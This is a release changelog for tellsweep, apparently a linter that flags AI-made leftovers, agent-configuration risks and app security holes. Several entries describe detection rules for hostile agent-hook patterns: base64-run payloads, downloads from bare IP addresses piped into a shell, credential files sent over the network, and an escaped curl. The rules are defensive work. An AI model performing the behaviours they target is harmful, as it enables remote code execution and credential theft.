- static-serves-root skips `COPY --from=`; upload-unsafe-name reads names with `$`; secret-in-log reads a template
  literal across lines; `--write-baseline` to a folder that isn't there exits 2; `--stdin` has the same size cap as
  a file.

## [0.23.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.23.0) - 2026-12-14

Ways to review what tellsweep found, and what it changed:

- `--format markdown` prints a summary a person can read: counts by level, a table of the rules found with links to
  their docs, the first 20 findings and, with `--baseline`, how many are new. `--summary-output <file>` adds the
  same summary to a file while the main report prints as before; it appends, so it can point at
  `$GITHUB_STEP_SUMMARY`. The Action's new `summary: true` input does that. Snippets and file names sit in code
  spans, so a scanned file can't put links, images or HTML on the page.
- Waivers can name an owner and a date to look again: `tellsweep-ok <rule>: <why>; owner=@team expires=2027-03-31`.
  After that day (UTC) the waiver keeps nothing, and a new `waiver-expired` finding (P1) points at it, with or
  without `--require-reason`. A date that isn't `YYYY-MM-DD` counts as passed. Both fields are optional, are left
  out of the reason, and change nothing for waivers that don't use them.
- `--list-waivers` lists every waiver in the folders: file, line, rules, reason, owner, date and whether it has
  expired. `--format json` for a script. It checks nothing else and exits 0.
- `--fix --diff` shows each change `--fix` makes as a unified diff before the report, `.gitignore` lines included;
  with `--dry-run` nothing is written. Each file's diff stops at 200 lines and says so. With `--format json` each
  target gets a `diffs` list. The diff is worked out in tellsweep, so a folder that isn't a git checkout gets one too.

## [0.22.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.22.0) - 2026-12-14

Security fixes:

- `--fix` no longer writes through a `.gitignore` that is a symbolic link. A repository could commit `.gitignore` as
  a link to a file outside itself, and `--fix` appended its ignore lines to that file. It now leaves the link alone
  and says which lines to add by hand. A linked `.tellsweepignore` or `robots.txt` is no longer read, and
  `tellsweep init` no longer writes through a link (even one that points at nothing yet).
- No snippet prints a key in full. `secret-in-log` and `jwt-no-expiry` quoted the call as written, so
  `console.log("using", apiKey, "sk_live_...")` put the key in the report and the CI log. They now show long
  space-free strings as `"…"`, and every rule's snippet has vendor-format keys masked the way `secret-in-code`
  masks them. Baselines that recorded those snippets see them as new findings once.
- HTML and CSS files over 2 MB are skipped and named on stderr. A 16 MB page took seconds and wrote a 150 MB SARIF
  file. `--max-file-size <MB>` raises the cap (and sets the 1 MB cap on other files).
- `--preset security` and `tellsweep audit` fail on P1 by default. The app security rules are all P1 or P2, so the
  P0 default passed a run that reported string-built SQL. A `--fail-on` or `failOn` you set still wins, and
  `tellsweep init --preset security` writes `"failOn": "P1"`.
- The Action has a `no-config` input, so a pull request can't loosen its own check by editing `.tellsweeprc.json`.
  docs/usage.md says what a pull request can still change and how to keep the gate in your hands.
- Node.js 22 or later. 18 and 20 no longer get security fixes from the Node.js project; CI tests 22, 24 and 26.
- `bench/corpus.mjs --check` also fails when a tell rule that fired on the human corpus stops finding anything, lists
  rules that find less, and says when the results file came from another version. The benchmark numbers in the
  README and docs are rerun at 0.21.0.
- A release workflow publishes to npm with a provenance statement and creates the GitHub Release from this file,
  with the tarball and its SHA-256. Workflow actions are pinned to commits and kept current by Dependabot.
  SECURITY.md lists supported versions and the disclosure process.

## [0.21.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.21.0) - 2026-12-13

- `prose-ai-phrases` reads the rest of no-ai-slop's list: tapestry, "this is huge", "studies show", "many argue",
  "I'll be honest", "the key point is", "solidifies its position", "Not a X. Not a Y." and the like (17 forms). Each
  is absent from the 21 human releases; the ones human docs use (robust, utilize, foster, "when it comes to") stay out.
- A second agent skill, [skills/tellsweep-rewrite/SKILL.md](skills/tellsweep-rewrite/SKILL.md): a coding agent runs
  `tellsweep --json`, rewrites the flagged prose, chat leftovers, comment wording and site copy in the writer's voice,
  then re-runs tellsweep until those findings are gone. It leaves stub and placeholder findings for a person, since
  rewording them would hide unfinished work. The CLI is unchanged: `--fix` still only deletes debris.

## [0.20.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.20.0) - 2026-12-12

- `tellsweep audit` says which languages its rules barely read. Most app security rules know JavaScript, TypeScript
  and Python; a Go repository used to come back "rules clean" on items no rule had looked at. The sheet now opens
  with a line per such language (`Go (32 files): 5 of the 31 app security rules read it`, with that language's own
  scanner to run), and an item marks itself "rules clean, but none of them read Go".
- `login-no-rate-limit` reads Go: gin, echo, fiber and chi `.POST("/login", ...)`, and net/http or gorilla
  `HandleFunc("POST /login", ...)`, quiet when the project uses `golang.org/x/time/rate`, tollbooth, httprate or
  ulule/limiter. On 14 Go projects (four clean-architecture templates and ten well-known Go apps) it found 5 login
  routes with no limiter, all real, and no false alarms.
- Fewer false alarms: a page pinned to a fixed size in pixels (`html, body { width: 1200px; height: 630px }`), the
  kind a script screenshots into a share image, is no longer checked as a served page (viewport, title,
  description, canonical, og:image).

## [0.19.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.19.0) - 2026-12-11

- App security: three Supabase rules for the holes behind most "free credits" bugs, all P1 and in item 8 of
  `tellsweep audit`: `supabase-definer-exposed` (a `security definer` function that writes, never checks the caller,
  and is not revoked from `anon` and `authenticated`, so anyone can call it through `/rest/v1/rpc`),
  `supabase-user-edits-billing` (a policy that lets users update their own row of a table with credits, a plan or a
  role in it) and `supabase-open-write-policy` (`with check (true)` on a payments or billing table, or a policy
  named for the service role with no `to service_role`).
- Fewer false alarms, found by running `tellsweep audit` over 87 repositories: `committed-env-file` treats any name
  ending in `.example`, `.sample`, `.template` or `.dist` as a template (`.env.production.example`);
  `client-price-trusted` no longer follows the request through a lookup in the server's own catalog
  (`PLANS.find((p) => p.id === plan)`) or a flag that picks between two server prices; `sql-string-built` passes
  values the code chose itself (an allow-list lookup with a literal fallback, an item of a CONSTANT list);
  `weak-password-hash` passes a SHA-256 pre-hash into bcrypt and the SHA-1 the Have I Been Pwned range API takes;
  `insecure-cookie` reads `httpOnly` from options spread in (`{ ...BASE_COOKIE_OPTIONS }`) and leaves CSRF
  double-submit cookies alone; `secret-in-log` ignores words inside strings in a template literal and `print` in
  scripts and seed files a person runs by hand; `phantom-import` skips a project folder with no package.json of its
  own in a repository of several.
- A file whose name is not UTF-8 (a Windows code page dash from an unzipped archive) no longer stops the run with
  "it went away during the run"; it is read like any other.
- Snippets no longer show a doubled parenthesis (`console.log((...`).

## [0.18.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.18.0) - 2026-12-11

- `tellsweep audit`: the app security pass plus a 14-item audit checklist (exposed admin routes, IDOR, API keys in
  frontend code, client-side price trust, negative quantities, unverified payment webhooks, coupon reuse, role
  escalation at signup, missing rate limits on login and OTP, prompt injection, XSS in user fields, unsafe file
  uploads, exposed `.env` or `.git`, SQL injection). For each item it shows the rules that cover it, what to check by
  hand, and the files to read. The business-logic items (IDOR, quantities, coupons) are leads, never findings.
  docs/audit.md maps the list; skills/tellsweep-audit/SKILL.md hands it to a coding agent.
- App security: seven new rules, off unless asked for like the rest of `--preset security`: `client-price-trusted`
  (P1, a payment amount read from the request), `role-from-request` (P1, a role set from the sign-up body, or admin
  checks on Supabase `user_metadata`), `static-serves-root` (P1, `express.static(__dirname)` and a Dockerfile copying
  the repo into nginx's web root), `upload-unsafe-name` (P1, an upload saved under the client's file name),
  `login-no-rate-limit` (P2), `admin-route-no-auth` (P2) and `prompt-injection-system` (P2, request text in a system
  prompt). `unsanitized-html` now reads server responses with request input in the HTML and `innerHTML` fed the page
  URL; `webhook-unverified` covers Lemon Squeezy, Paddle, Razorpay, PayPal and Shopify.

## [0.17.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.17.0) - 2026-12-10

- App security: four new rules for framework and server settings, all P2 and off unless asked for like the rest of
  `--preset security`: `signing-key-in-code` (a Django `SECRET_KEY`, Flask `secret_key` or Rails production
  `secret_key_base` written into the code), `allowed-hosts-wildcard` (Django `ALLOWED_HOSTS = ['*']`),
  `debug-endpoint-exposed` (Spring Boot actuator `*`, `heapdump`, `jolokia` or `shutdown` on the web, the H2
  console open to other machines) and `nginx-alias-traversal` (`location /static { alias /srv/static/; }`).
  `unsanitized-html` now reads Django's `'autoescape': False`, `tls-verify-off` cloudflared's `noTLSVerify: true`,
  `debug-mode-on` Rails' `consider_all_requests_local = true` in production, and `stack-trace-response` Spring
  Boot's `include-stacktrace=always`. The list comes from the framework defaults in Cloudflare's security-audit-skill.

## [0.16.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.16.0) - 2026-12-09

- App security: `--preset security` (also `"preset": "security"` and `tellsweep init --preset security`) runs a
  first security pass over an app's files. 17 new rules in a new `security` category: `sql-string-built`,
  `weak-password-hash`, `open-database-rules` (Firebase test mode), `supabase-no-rls` and `webhook-unverified`
  (P1); `unsanitized-html`, `cors-wildcard`, `insecure-cookie`, `jwt-no-expiry`, `upload-no-limit`,
  `public-bucket`, `stack-trace-response`, `debug-mode-on`, `tls-verify-off`, `secret-in-log`, `env-not-ignored`
  and `no-security-headers` (P2). They are off unless asked for (the preset, or a rule named in
  `.tellsweeprc.json`), so a plain run and existing CI are unchanged. [docs/security.md](docs/security.md) maps a
  30-item security checklist: what tellsweep checks, and what needs the running app, a person or a dashboard.

## [0.15.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.15.0) - 2026-12-08

- Launch readiness: `--preset launch` (also `"preset": "launch"` and `tellsweep init --preset launch`) checks a
  website for what it most often ships without. New site rules `no-privacy-page` (P1), `no-terms-page`,
  `no-favicon`, `no-404-page`, `heavy-image`, `broken-link`, `form-no-validation` and `relative-og-image` (P2).
  The whole-site checks run only on a folder that is a website, so a library with HTML examples stays quiet.
  [docs/launch.md](docs/launch.md) maps a 20-item launch checklist: what tellsweep checks, and what needs the live
  site (HTTPS, speed, real contrast, mobile layout: run Lighthouse) or a person (cookie consent, analytics, spam
  protection, one clear call to action).
- New rule `public-env-secret` (P1): a server-only secret named so the build ships it to the browser
  (`VITE_OPENAI_API_KEY`, `NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY`), or put into the bundle by a Vite `define`.
- `secret-in-code` knows Supabase secret keys (`sb_secret_...`) and service_role JWTs, and skips values that say
  they are fakes (`sb_secret_fixture_not_a_real_key`).
- `robots-sitemap` looks in `public/`, `static/` and `src/` too, counts Next's `app/robots.ts` and `app/sitemap.ts`,
  sitemap plugins, `jekyll-sitemap` and Hugo, and runs only on a folder that is a website. It no longer reports
  libraries whose HTML is examples or test pages (16 findings in 8 of the 21 pre-2022 releases are gone).

## [0.14.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.14.0) - 2026-12-08

- Agent hooks beyond Claude Code: `agent-remote-exec` and `hidden-instruction-char` now read the hook files of
  Codex (`.codex/hooks.json`, `.codex/config.toml`), Cursor (`.cursor/hooks.json`), GitHub Copilot
  (`.github/hooks/*.json`, `.github/copilot/settings.json`), Gemini CLI (`.gemini/settings.json`), Windsurf
  (`.windsurf/hooks.json`), Devin Local (`.devin/hooks.v1.json`), Qoder (`.qoder/settings.json`), Kiro
  (`.kiro/hooks/`) and plugins (`.claude-plugin/plugin.json`, `hooks/hooks.json`), at the paths each tool documents.
  A hook runs with your shell on every session or prompt. The MCP rules read the servers a plugin declares in
  `.claude-plugin/plugin.json`.
- Slash commands and subagents: Gemini and Qwen `.toml` commands, `.opencode/`, `.codex/prompts/`, and a plugin's
  `commands/` and `agents/` files (when they have front matter or a TOML prompt) are read as agent instructions. In
  JSON and TOML, a `\u` escape is read as the agent reads it, so `\u0063url` is `curl`.
- `agent-permission-bypass` flags `allowed-tools: Bash` (unscoped) in a skill's or slash command's front matter and
  `permissionMode: bypassPermissions` in a subagent. `Bash(git diff:*)` and other scoped entries are fine.
- `hidden-instruction-char` finds more ways to hide text: escape sequences, backspaces and other control
  characters (they hide text when the file is shown in a terminal), a carriage return without a line feed, Hangul
  fillers, the combining grapheme joiner, the line and paragraph separators, left-to-right and right-to-left marks
  away from Hebrew or Arabic, and runs of variation selectors. These cases, and the escape and command-file ones
  above, come from ponytail-sec's skill-guard tests (MIT).
- Fewer false alarms: "harness" counts as a stock phrase only as a verb ("harness the power of"), not as a test
  harness; and `phantom-import` accepts a module the project types by hand in a `.d.ts`
  (`declare module 'claude-code' { ... }`), which is how an editor or agent plugin API is imported. Both turned up
  when tellsweep ran over the ponytail plugin.

## [0.13.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.13.0) - 2026-12-08

- New benchmark, [docs/agent-benchmark.md](docs/agent-benchmark.md): tellsweep, Cisco's AI Skill Scanner and Piton
  on 200 labeled skills from MalSkills (`node bench/skills-benchmark.mjs`). tellsweep flags 87 of 100 malicious
  skills and 0 of 100 benign ones; the page lists why that number is a best case.
- New rule `agent-remote-exec` (P1): a skill (`SKILL.md` and files in a `skills/` folder), an agent rule file or a
  Claude Code hook with a command that runs a base64-encoded payload, unpacks a password-protected archive, pipes a
  download from a bare IP address or a paste site into a shell, or sends a credential file over the network. These are
  the patterns Snyk's ToxicSkills study found in malicious marketplace skills. Vendor installers from a named host are
  left alone.
- New rule `mcp-unfrozen-launcher` (P2): an MCP server pinned to a version but still started with `npx`, `uvx`,
  `bunx` or `pnpm dlx`. The pin holds the package, not what it depends on: those are resolved fresh from the registry,
  so the code that runs changes while the version stays the same. `--before=<date>` for npx or `--exclude-newer
  <date>` for uvx freezes them. `mcp-unpinned-server`'s fix text now says a version pin alone isn't enough.

## [0.12.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.12.0) - 2026-12-07

- React components: the copy rules (`slop-copy`, `filler-copy`, `invented-metric`, `unverified-claim`,
  `fake-urgency`, `proof-claim`) and `emoji-icon` read the text in `.jsx` and `.tsx` files, and `purple-gradient` and
  `trust-gradient` read inline `style={{ background: ... }}` objects. Tests, stories and fixtures are skipped. The
  accessibility and search checks still need a whole HTML page.
- Tailwind classes: `purple-gradient`, `trust-gradient`, `gradient-text`, `left-accent-card` and `glow-shadow` now read
  the class lists in `.jsx`, `.tsx`, `.vue`, `.svelte` and `.astro` components and in HTML (`className`, `class`,
  `:class`, `cn()`, `clsx()`, `cva()`, `twMerge()`), so a React page built by Lovable, Bolt or v0 is checked too.
  They fire on none of three human-built Tailwind apps from 2021 (Cal.com, Headless UI, Next.js Commerce).

## [0.11.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.11.0) - 2026-12-07

- The README is down from about 9,300 words to about 1,100: the demo and what it catches come first. The rest moved
  to `docs/`: every option and setting in `docs/usage.md`, the evidence tables in `docs/evidence.md`, the rule
  table with examples in `docs/what-it-catches.md`, and credits in `docs/credits.md` (shipped in the npm package).
- `tellsweep init` sets a repository up in one step: it writes a `.tellsweeprc.json` and a GitHub Actions workflow
  pinned to this release (never over a file that's already there), runs a first check and says what to do next.
- Presets: `--preset agent` runs only what AI tools leave in a repository (pasted chat, tool and backup files,
  keys, MCP and agent settings, code leftovers); `--preset site` runs only the HTML and CSS checks. Also
  `"preset"` in `.tellsweeprc.json` and the Action's `preset` input. A rule the config names with a level still runs.
- The six site rules about the look (`purple-gradient`, `trust-gradient`, `ai-default-indigo`, `emoji-icon`,
  `left-accent-card`, `instrument-serif-italic`) are P1 now, not P0, so they no longer fail a build by default. A
  human designer can choose any of them on purpose. P0 stays for what nobody should ship: pasted chatbot replies,
  code a model left out, live keys, placeholder copy and stock claims. To keep the old behavior, set them to `"P0"`
  under `rules` in `.tellsweeprc.json`, or run with `--fail-on P1`.
- `.tellsweeprc.json` is found from a subfolder too: tellsweep looks in the folder it runs from, then each folder
  above it, up to the top of the git checkout.
- A file or folder tellsweep can't read (no permission) is a one-line message and exit code 2, not a stack trace and
  exit 1. Exit 1 now always means "found something", so a build can tell the two apart.
- `npm version` now updates the README's pre-commit `rev:` on Windows too (CRLF line endings hid it in 0.10.0).
- Files saved on Windows read the same as any other. A byte-order mark no longer hides a chatbot opener on line 1
  or breaks the JSON of an MCP or agent settings file, and CRLF line ends no longer slip past rules that look at
  the end of a line. `--fix` keeps a file's line ends and byte-order mark as they were.
- A `.tellsweeprc.json` or baseline with a byte-order mark (PowerShell 5 writes one) loads instead of failing.
- `npx tellsweep` with no folder checks the current one, instead of printing the help.
- A path that doesn't exist is a one-line message and exit code 2, not a stack trace and exit 1. Other usage
  mistakes print one line and point to `--help`, on stderr, instead of the whole option list.
- `--version` (`-v`).
- "1 finding", not "1 findings".
- New issue forms for a false alarm and for a bug, and a link to private security reporting.

## [0.10.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.10.0) - 2026-12-07

- `bench/ai-sample.mjs` and [docs/ai-sample.md](docs/ai-sample.md): how often each rule fires on 200 AI-built repos,
  next to the human releases, with the site rules split into look and copy signals and accessibility and search checks.
- `phantom-import` skips build-time modules from Docusaurus, VuePress, Qwik City and k6.
- `--format junit`: JUnit XML for GitLab, Jenkins, Azure Pipelines and CircleCI test reports. Findings at the
  `--fail-on` level are failed tests; the rest pass with their text attached.
- `--rules <folder>` (and the Action's `rules` input) adds a team's own rules, one `.mjs` file each, without a fork.
- The GitHub Action takes a `config` input: a `.tellsweeprc.json` other than the one at the repository root, for
  monorepos with settings per package.
- `npm version` also keeps the README's pre-commit `rev:` in step with the release.

## [0.9.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.9.0) - 2026-12-07: rule index and measured precision

- Every rule now has a category and the release it arrived in. `--list-rules` shows the category and
  `--category <name>` filters by it. `--explain` says more. SARIF results link to the rule's docs.
- `docs/rules.md`: a generated index of every rule.
- The human-code benchmark grew from 8 releases to 21 (13,263 files, now covering PHP, Ruby, C#, Kotlin, Java, Swift,
  Scala, Elixir, Lua, Dart and C). It runs on every pull request.
- Fewer false alarms: private-key samples in tests, docs and doc comments, PEM headers with no key, doc-comment URL
  examples, generator templates, wrapped comment sentences and built bundles no longer fire.
- `docs/precision.md`: how often each rule fires on human code (97 findings across the 21 releases, none P0), what
  each finding was, and the false alarms we kept on purpose.

## [0.8.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.8.0) - 2026-12-07: stdin, quiet mode, config schema

- `--quiet` (`-q`) prints the findings only, with no headers, counts or explanations.
- `--stdin --stdin-filename <path>` lints text piped in, for editors.
  `--stats` reports time per rule.
- `.tellsweeprc.schema.json`: add `"$schema"` to your config for editor autocomplete and checking.
- `agent-permission-bypass` catches `"*"` in an `allowedCommands` list (Roo Code, Cline-style settings).
- The README lists the ideas we checked and left out, with the evidence.

## [0.7.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.7.0) - 2026-12-07: config file, pre-commit hook, wider agent pack

- `.tellsweeprc.json`: shared settings, per-rule levels (or "off") and per-path overrides. The command line wins.
- `--staged` and a pre-commit hook (`.pre-commit-hooks.yaml`).
- `--output <file>` and `--max-warnings <n>`.
- `agent-permission-bypass` reads `.vscode/settings.json` and `.cursor/cli.json`; new `mcp-auto-approve` (P2);
  Replit's `.local/` state in `ai-tool-file` (37 tell rules).
- The README's Action examples now pin the current release and stay in step on `npm version`.
- The Action's `fail-on` default is now empty, so a config file's setting applies.

## [0.6.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.6.0) - 2026-12-07: agent permission bypasses and hidden instructions

- New: `agent-permission-bypass` (P1): `bypassPermissions` or Bash allowed outright in `.claude/settings.json`,
  `--dangerously-skip-permissions`, `danger-full-access` in `.codex/config.toml`.
- New: `hidden-instruction-char` (P1): zero-width, bidi and tag characters in CLAUDE.md, AGENTS.md, rule files,
  SKILL.md and MCP configs.
- `prompt-echo-comment` also catches "per the task" and "per the plan" (36 tell rules).

## [0.5.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.5.0) - 2026-12-06: agent files, MCP configs, SARIF and baselines

- `ai-tool-file` knows about 20 more agent local-state paths; `secret-in-code` reads Aider histories and Jupyter
  `.chat` files.
- New MCP rules: `mcp-inline-secret` (P1), `mcp-unpinned-server` and `mcp-shell-wrapper` (P2) (34 tell rules).
- `--format sarif` for GitHub code scanning.
- `--baseline` and `--write-baseline` so CI fails only on new findings (never hides a P0). Action input `baseline`.
- `--list-rules` and `--explain <rule>`.

## [0.4.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.4.0) - 2026-12-06: Humanizer patterns

- New: `bold-label-list`, `title-case-heading`, `section-label-comment` (31 tell rules).
- Wider `emdash-prose`, `chat-signoff`, `ai-self-reference` and `prose-ai-phrases` (Humanizer, stop-slop and
  SlopMonster patterns, all MIT and credited).

## [0.3.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.3.0) - 2026-12-06: eight tells mined from 139 AI-built repos

- New: `backup-file`, `ai-report-doc`, `builder-readme`, `stand-in-comment`, `fake-latency`, `change-label-comment`,
  `emdash-comment`, `done-heading` (each fires in 4% to 29% of the AI-built repos and in none of the human ones).
- New: `emdash-prose`, and the no-ai-slop phrase list in `prose-ai-phrases` (28 tell rules).

## [0.2.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.2.0) - 2026-12-06: strict CI and a false-alarm benchmark

- Waivers can carry a reason (`tellsweep-ok <rule>: <why>`), and `--require-reason` makes a bare waiver a finding.
- New: `hedging-comment` and `local-path-leak` (19 tell rules).
- A before-and-after sample for each rule, and a benchmark over pre-2022 human releases that CI holds to a baseline.

## [0.1.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.1.0) - 2026-12-06: first release

tellsweep finds the leftovers and tells that show something was AI-made, and cleans up the debris.

- 17 tell rules for code, docs and repos: chat preambles and sign-offs, "As an AI language model", ChatGPT
  citation markers, elided code ("// ... existing code ..."), stub comments, placeholder values, phantom imports,
  emoji logs, box-drawing banners, undeclared Python imports, Markdown emoji headings, committed .env files, AI
  tool files and live-looking API keys.
- 115 site rules for the stock AI look and for HTML and CSS quality: purple gradients, emoji icons, Instrument
  Serif italics, filler copy, plus accessibility, SEO and motion checks.
- `--fix` removes debris only: chat preambles and sign-offs, citation markers, comments written to the chat,
  box-drawing banners. Committed AI-tool and `.env` files are untracked and added to `.gitignore`, never deleted.
  It never rewrites your copy or design. `--dry-run` shows what it would change.
- `--fail-on`, `--format github`, `--changed <ref>`, and a GitHub Action.
- `tellsweep-ok` comments keep a finding on purpose.
- Zero dependencies, Node 18+, MIT.
